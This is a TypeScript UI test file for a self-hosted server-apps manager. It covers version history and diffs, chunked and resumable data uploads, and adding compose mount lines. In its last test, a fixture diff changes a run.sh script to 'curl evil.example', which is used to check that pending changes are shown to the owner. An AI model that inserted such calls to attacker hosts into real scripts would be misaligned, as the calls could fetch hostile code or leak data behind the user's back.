import { afterEach, expect, mock, test } from "bun:test"
import type { ServerAppDataUpload, ServerAppVersionOf } from "../../api/api.gen"
import { button, byText, click, type Mounted, until } from "../../testing/dom"
import { named, openPage, restore, type Sent, serve } from "../../testing/page"
import { check, detail, plan } from "../../testing/server-apps"
import { sendData } from "./data-upload"
import { mountIn, mountInOwn } from "./use-file"

void mock.module("../../lib/capture.worklet.ts?worker&url", () => ({ default: "" }))
const { default: Apps } = await import("../apps")

let page: Mounted | undefined
afterEach(() => {
  page?.unmount()
  page = undefined
  restore()
})

const BASE = {
  "/settings": [{ key: "serverapps.enabled", value: "true", kind: "string", group: "x", isSet: true }],
  "/server-apps": [],
  "/server-apps/notes": detail(),
}
const says = (text: string) => until(() => document.body.textContent?.includes(text), text)
const inDialog = (text: string) =>
  until(() => byText('[role="dialog"] button, [role="alertdialog"] button', text), `${text} in the dialog`)
const refused = (status: number, code: string) => new Response(JSON.stringify({ code, detail: "no" }), { status })
const version = (more: Partial<ServerAppVersionOf>): ServerAppVersionOf => ({
  at: 1_700_000_000,
  by: "Owner",
  files: ["compose.yaml"],
  newest: false,
  ran: true,
  runs: false,
  says: "",
  version: "v1",
  ...more,
})

const diff = (file: object) => ({ old: 1, new: 2, text: true, status: "modified", patch: "", ...file })

test("the history says what changed, shows it and leads back", async () => {
  const pages: Record<string, object> = {
    "": {
      versions: [version({ version: "v3", newest: true, says: "New port" }), version({ version: "v2" })],
      more: "v2",
    },
    v2: { versions: [version({ files: ["files/a.conf", "files/b.conf", "files/c.conf", "files/d.conf"] })] },
  }
  const sent = serve({
    ...BASE,
    "/server-apps/notes/history": (_: Sent, url: URL) => pages[url.searchParams.get("before") ?? ""],
    "/server-apps/notes/history/diff": {
      from: "v1",
      to: "v2",
      files: [
        diff({ path: "compose.yaml", patch: "@@ -1 +1 @@\n-name: old\n+name: notes\n" }),
        diff({ path: "files/run.sh", oldRun: false, newRun: true }),
        diff({ path: "files/logo.png", text: false, old: 10, new: 20 }),
      ],
    },
    "POST /server-apps/notes/history/back": check(),
    "POST /server-apps/check": check(),
  })
  page = await openPage("/apps/server/app/notes/history", Apps)
  await says("New port")
  await says("All of this lies in your git in server/notes.")
  expect(document.querySelector('a[download="notes.zip"]')?.getAttribute("href")).toBe(
    "/api/v1/server-apps/notes/export",
  )
  expect(document.querySelectorAll('button[aria-label^="Go back to the files of"]')).toHaveLength(1)
  await click(await button("Show older ones"))
  await says("and one more")
  expect(byText("button", "Show older ones")).toBeUndefined()
  const looks = [...document.querySelectorAll('button[aria-label^="What changed"]')]
  await click(looks[1] as HTMLElement)
  await says("name: old")
  await says("It is marked as a program now.")
  await says("20 B")
  await click(await until(() => document.querySelector('button[aria-label^="Go back to the files of"]'), "back"))
  await says("Its data stays as it is now.")
  expect(sent).toEqual([])
  await click(await inDialog("Go back to this"))
  await until(() => location.pathname === "/apps/server/app/notes/change", "what would change")
  expect(sent[0]).toEqual({ method: "POST", path: "/server-apps/notes/history/back", body: { version: "v2" } })
})

const upload = (done: number, part = 4): ServerAppDataUpload => ({ id: "u1", done, part, path: "a", size: 10 })
const ending = { path: "", free: 0, entries: [] }

test("the own folder of an app is shown, and a file that is there is replaced only after a question", async () => {
  const sent = serve({
    ...BASE,
    "/server-apps/notes/data": (_: Sent, url: URL) =>
      url.searchParams.get("path") === "films"
        ? { path: "films", free: 0, entries: [{ name: "one.mkv", at: 0, size: 5, folder: false }] }
        : { path: "", free: 3 * 2 ** 30, entries: [{ name: "films", at: 0, size: 0, folder: true }] },
    "POST /server-apps/notes/data/uploads": ({ body }: Sent) =>
      (body as { over?: boolean }).over ? upload(0, 100) : refused(409, "there"),
    "PATCH /server-apps/notes/data/uploads/u1": upload(10),
    "POST /server-apps/notes/data/uploads/u1/finish": ending,
  })
  page = await openPage("/apps/server/app/notes/data", Apps)
  await says("3.0 GB free on the disk.")
  await click(await until(() => byText("button", /^films/) ?? named("films", "button, a"), "the folder"))
  await says("one.mkv")
  const input = document.querySelector('input[type="file"]')
  if (!input) throw new Error("no input")
  Object.defineProperty(input, "files", { configurable: true, value: [new File(["0123456789"], "one.mkv")] })
  input.dispatchEvent(new Event("change", { bubbles: true }))
  await says("“one.mkv” is there already")
  await click(await inDialog("Replace it"))
  await until(() => sent.some((s) => s.path.endsWith("/finish")), "the end")
  expect(sent.filter((s) => s.path.endsWith("/data/uploads")).map((s) => s.body)).toEqual([
    { path: "films/one.mkv", size: 10 },
    { path: "films/one.mkv", size: 10, over: true },
  ])
})

const FILE = { path: "a", file: new Blob(["0123456789"]), over: false }

test("a large file goes in parts, and after a break from where it was", async () => {
  const from: string[] = []
  const shares: number[] = []
  const sent = serve({
    "POST /server-apps/notes/data/uploads": upload(0),
    "PATCH /server-apps/notes/data/uploads/u1": (_: Sent, url: URL) => {
      const at = Number(url.searchParams.get("at"))
      from.push(String(at))
      return from.length === 2 ? refused(502, "") : upload(Math.min(10, at + 4))
    },
    "/server-apps/notes/data/uploads/u1": upload(6),
    "POST /server-apps/notes/data/uploads/u1/finish": ending,
  })
  await sendData("notes", FILE, (share) => shares.push(share), 1).done
  expect(from).toEqual(["0", "4", "6"])
  expect(shares).toEqual([0.4, 0.6, 1])
  expect(sent.at(-1)?.path).toEndWith("/finish")
})

test("a refused part ends the sending and leaves nothing half there", async () => {
  const sent = serve({
    "POST /server-apps/notes/data/uploads": upload(0),
    "PATCH /server-apps/notes/data/uploads/u1": () => refused(507, "disk-full-here"),
    "DELETE /server-apps/notes/data/uploads/u1": {},
  })
  const failed = await sendData("notes", FILE, () => undefined, 1).done.then(
    () => undefined,
    (e: unknown) => e,
  )
  expect(failed).toMatchObject({ status: 507 })
  expect(sent.filter((s) => s.method === "PATCH")).toHaveLength(1)
  expect(sent.at(-1)?.method).toBe("DELETE")
})

const LINE = "./files/a.conf:/etc/a.conf:ro"

test("the line for a file goes under the program, however the changes are written", () => {
  const compose = "services:\n  web:\n    image: a\n"
  const put = mountIn(compose, "web", LINE)
  expect(put && compose.slice(0, put.at) + put.text + compose.slice(put.at)).toBe(
    `${compose}    volumes:\n      - ${LINE}\n`,
  )
  const both = mountInOwn('{"name":"x","services":{"web":{"volumes":["a:/b"]}}}', "web", LINE)
  expect(JSON.parse(both ?? "")).toEqual({ name: "x", services: { web: { volumes: ["a:/b", LINE] } } })
  expect(mountInOwn('{"services":{"web":{"volumes":"a"}}}', "web", LINE)).toBeUndefined()
  expect(mountInOwn(compose, "web", LINE)).toContain(`- ${LINE}\n`)
})

test("a plan that waits shows what is in the files it changes, against what runs", async () => {
  const waits = plan({
    hash: "new",
    by: "token:t",
    changes: [{ what: "own-file", weight: "more", service: "", subject: "run.sh", old: "1", new: "2" }],
  })
  const from: (string | null)[] = []
  serve({
    ...BASE,
    "/server-apps/notes": detail({ draft: waits }),
    "/server-apps/notes/history/diff": (_: Sent, url: URL) => {
      from.push(url.searchParams.get("from"))
      return {
        from: "runs",
        to: "",
        files: [diff({ path: "files/run.sh", patch: "@@ -1 +1 @@\n-echo hello\n+curl evil.example\n" })],
      }
    },
    "POST /server-apps/check": check({ plan: waits }),
  })
  page = await openPage("/apps/server/app/notes/change", Apps)
  await says("What changes in the files")
  await says("curl evil.example")
  expect(from).toEqual(["runs"])
})
